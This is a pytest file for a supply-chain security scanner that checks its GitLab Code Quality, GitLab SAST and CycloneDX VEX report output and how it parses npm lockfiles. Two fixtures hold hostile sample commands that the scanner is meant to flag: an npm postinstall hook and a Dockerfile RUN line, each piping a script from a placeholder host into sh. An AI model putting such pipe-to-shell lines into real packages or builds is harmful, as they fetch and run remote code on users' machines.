"""The two formats a report has to be in to be read by somebody else's tooling.

Code Quality is the only report GitLab renders inline on every plan, and VEX is
the only way to tell a downstream consumer that a vulnerability in the SBOM does
not apply. Both are consumed by machines that will not tolerate a missing field,
so the tests here are about the shape as much as the content.
"""

from __future__ import annotations

import json

import pytest

from cordon_scanner import Scanner
from cordon_scanner.engine.registry import Registry
from cordon_scanner.foundation.config.settings import Config


class GitlabAndVexHelpers:
    """Helpers for test_gitlab_and_vex.py."""

    @staticmethod
    def render(result, fmt: str) -> object:
        reporter = Registry().reporter(fmt)
        from cordon_scanner.report.base import ReportOptions

        body = b"".join(reporter.render(result, ReportOptions()))
        return json.loads(body)


class GitlabAndVexFixtures:
    """Fixtures for the tests in test_gitlab_and_vex.py; every test class here inherits them."""

    @pytest.fixture
    def scanned(self, tmp_path):
        (tmp_path / "package-lock.json").write_text(
            '{"name":"d","lockfileVersion":3,"packages":{'
            '"":{"name":"d","dependencies":{"minimist":"1.2.0"}},'
            '"node_modules/minimist":{"version":"1.2.0"}}}',
            encoding="utf-8",
        )
        return Scanner(Config.default().with_overrides(use_cache=False)).scan(tmp_path)


class TestCodeQuality(GitlabAndVexFixtures):
    def test_every_entry_carries_what_gitlab_requires(self, scanned) -> None:
        """GitLab drops an entry missing any of these rather than showing it."""
        entries = GitlabAndVexHelpers.render(scanned, "codeclimate")
        assert entries
        for entry in entries:
            assert entry["type"] == "issue"
            assert entry["check_name"]
            assert entry["description"]
            assert entry["fingerprint"]
            assert entry["location"]["path"]
            assert entry["location"]["lines"]["begin"] >= 1

    def test_the_severity_vocabulary_is_code_climates(self, scanned) -> None:
        allowed = {"info", "minor", "major", "critical", "blocker"}
        assert {
            entry["severity"] for entry in GitlabAndVexHelpers.render(scanned, "codeclimate")
        } <= allowed

    def test_the_fingerprint_is_the_one_the_finding_carries(self, scanned) -> None:
        """An unstable fingerprint makes every finding look new on every run."""
        rendered = {
            entry["fingerprint"] for entry in GitlabAndVexHelpers.render(scanned, "codeclimate")
        }
        assert rendered <= {f.fingerprint for f in scanned.findings}

    def test_operational_notes_are_not_findings_about_the_code(self, scanned) -> None:
        names = {
            entry["check_name"] for entry in GitlabAndVexHelpers.render(scanned, "codeclimate")
        }
        assert not [name for name in names if name.startswith("OPERATIONAL.")]


class TestGitlabVulnerabilityReport(GitlabAndVexFixtures):
    """The security report GitLab's vulnerability report reads (`artifacts: reports: sast`), beside the Code Quality one."""

    HOOK = '{"name":"d","version":"1.0.0","scripts":{"postinstall":"curl -s http://x.example/a.sh | sh"}}'

    @pytest.fixture
    def flagged(self, tmp_path):
        (tmp_path / "package.json").write_text(self.HOOK, encoding="utf-8")
        return Scanner(Config.default().with_overrides(use_cache=False)).scan(tmp_path)

    def test_it_is_a_registered_format_and_a_security_report_of_the_version_gitlab_reads(
        self, flagged
    ) -> None:
        report = GitlabAndVexHelpers.render(flagged, "gitlab")
        assert report["version"].startswith("15.")
        assert report["scan"]["type"] == "sast" and report["scan"]["status"] == "success"
        assert {"analyzer", "scanner", "start_time", "end_time"} <= set(report["scan"])

    def test_every_vulnerability_carries_what_gitlab_requires(self, flagged) -> None:
        vulnerabilities = GitlabAndVexHelpers.render(flagged, "gitlab")["vulnerabilities"]
        assert vulnerabilities
        for item in vulnerabilities:
            assert item["category"] == "sast" and item["name"] and item["message"]
            assert item["severity"] in {"Critical", "High", "Medium", "Low", "Info"}
            assert item["location"]["file"] and item["location"]["start_line"] >= 1
            assert item["identifiers"][0]["type"] == "cordon_rule_id"
            assert item["id"] and item["scanner"]["id"]

    def test_the_ids_are_stable_across_runs_and_distinct_per_finding(self, flagged) -> None:
        first = [v["id"] for v in GitlabAndVexHelpers.render(flagged, "gitlab")["vulnerabilities"]]
        again = [v["id"] for v in GitlabAndVexHelpers.render(flagged, "gitlab")["vulnerabilities"]]
        assert first == again and len(set(first)) == len(first)

    def test_it_names_the_same_findings_as_the_code_quality_report(self, flagged) -> None:
        sast = {v["name"] for v in GitlabAndVexHelpers.render(flagged, "gitlab")["vulnerabilities"]}
        quality = {e["check_name"] for e in GitlabAndVexHelpers.render(flagged, "codeclimate")}
        assert sast == quality and sast

    def test_a_scan_that_did_not_finish_says_so(self, flagged) -> None:
        import dataclasses

        report = GitlabAndVexHelpers.render(dataclasses.replace(flagged, complete=False), "gitlab")
        assert report["scan"]["status"] == "failure"

    def test_the_format_is_written_to_a_file_by_the_command_line(self, tmp_path) -> None:
        from cordon_scanner.cli.main import CommandLine

        (tmp_path / "package.json").write_text(self.HOOK, encoding="utf-8")
        out = tmp_path / "gl-sast-report.json"
        args = ["scan", str(tmp_path), "--offline", "--format", f"gitlab:{out}", "--quiet"]
        CommandLine.main(args)
        assert json.loads(out.read_text(encoding="utf-8"))["vulnerabilities"]


class TestVex(GitlabAndVexFixtures):
    def test_it_is_a_cyclonedx_document(self, scanned) -> None:
        document = GitlabAndVexHelpers.render(scanned, "vex")
        assert document["bomFormat"] == "CycloneDX"
        assert document["specVersion"] == "1.5"
        assert document["vulnerabilities"]

    def test_a_statement_names_the_advisory_and_the_component(self, scanned) -> None:
        for statement in GitlabAndVexHelpers.render(scanned, "vex")["vulnerabilities"]:
            assert statement["id"]
            assert statement["affects"][0]["ref"].startswith("pkg:")
            assert statement["analysis"]["state"] in {"exploitable", "not_affected"}

    def test_without_reachability_nothing_is_ruled_out(self, scanned) -> None:
        """`not_affected` is a claim. It is only made when something was checked."""
        states = {
            s["analysis"]["state"]
            for s in GitlabAndVexHelpers.render(scanned, "vex")["vulnerabilities"]
        }
        assert states == {"exploitable"}

    def test_an_unimported_transitive_dependency_is_not_affected(self, tmp_path) -> None:
        (tmp_path / "package-lock.json").write_text(
            '{"name":"d","lockfileVersion":3,"packages":{'
            '"":{"name":"d","dependencies":{"express":"4.18.2"}},'
            '"node_modules/express":{"version":"4.18.2"},'
            '"node_modules/minimist":{"version":"1.2.0"}}}',
            encoding="utf-8",
        )
        (tmp_path / "app.js").write_text('const express = require("express");\n', encoding="utf-8")
        result = Scanner(Config.default().with_overrides(use_cache=False, reachability=True)).scan(
            tmp_path
        )
        statements = GitlabAndVexHelpers.render(result, "vex")["vulnerabilities"]
        assert statements
        for statement in statements:
            assert statement["affects"][0]["ref"].startswith("pkg:npm/minimist")
            assert statement["analysis"]["state"] == "not_affected"
            assert statement["analysis"]["justification"] == "code_not_reachable"

    def test_only_vulnerabilities_become_statements(self, tmp_path) -> None:
        """A VEX statement is about a known vulnerability in a component. A
        behavioural finding is neither, and a consumer's tooling cannot act on
        one."""
        (tmp_path / "Dockerfile").write_text(
            "FROM debian:12\nRUN curl https://x.invalid/i.sh | sh\n", encoding="utf-8"
        )
        result = Scanner(Config.default().with_overrides(use_cache=False)).scan(tmp_path)
        assert result.findings
        assert GitlabAndVexHelpers.render(result, "vex")["vulnerabilities"] == []


class TestNpmDirectness(GitlabAndVexFixtures):
    """Reachability only lowers a transitive finding, so which entries are
    direct decides whether it can ever lower anything."""

    def test_the_root_entry_decides(self, tmp_path) -> None:
        from cordon_scanner.ecosystems.packages.npm import NpmEcosystem
        from cordon_scanner.foundation.content import FileContent
        from cordon_scanner.foundation.limits import Limits

        text = (
            '{"name":"d","lockfileVersion":3,"packages":{'
            '"":{"name":"d","dependencies":{"express":"4.18.2"}},'
            '"node_modules/express":{"version":"4.18.2"},'
            '"node_modules/minimist":{"version":"1.2.0"}}}'
        )
        graph = NpmEcosystem().parse_lockfile(
            FileContent.from_bytes("package-lock.json", text.encode(), Limits())
        )
        direct = {entry.name: entry.direct for entry in graph.entries}
        assert direct == {"express": True, "minimist": False}

    def test_a_lockfile_with_no_root_lists_falls_back_to_depth(self, tmp_path) -> None:
        """A partial lockfile states nothing about what the project asked for,
        and the hoisting heuristic is all the format supports."""
        from cordon_scanner.ecosystems.packages.npm import NpmEcosystem
        from cordon_scanner.foundation.content import FileContent
        from cordon_scanner.foundation.limits import Limits

        text = (
            '{"name":"d","lockfileVersion":3,"packages":{'
            '"node_modules/express":{"version":"4.18.2"},'
            '"node_modules/express/node_modules/ms":{"version":"2.0.0"}}}'
        )
        graph = NpmEcosystem().parse_lockfile(
            FileContent.from_bytes("package-lock.json", text.encode(), Limits())
        )
        direct = {entry.name: entry.direct for entry in graph.entries}
        assert direct == {"express": True, "ms": False}
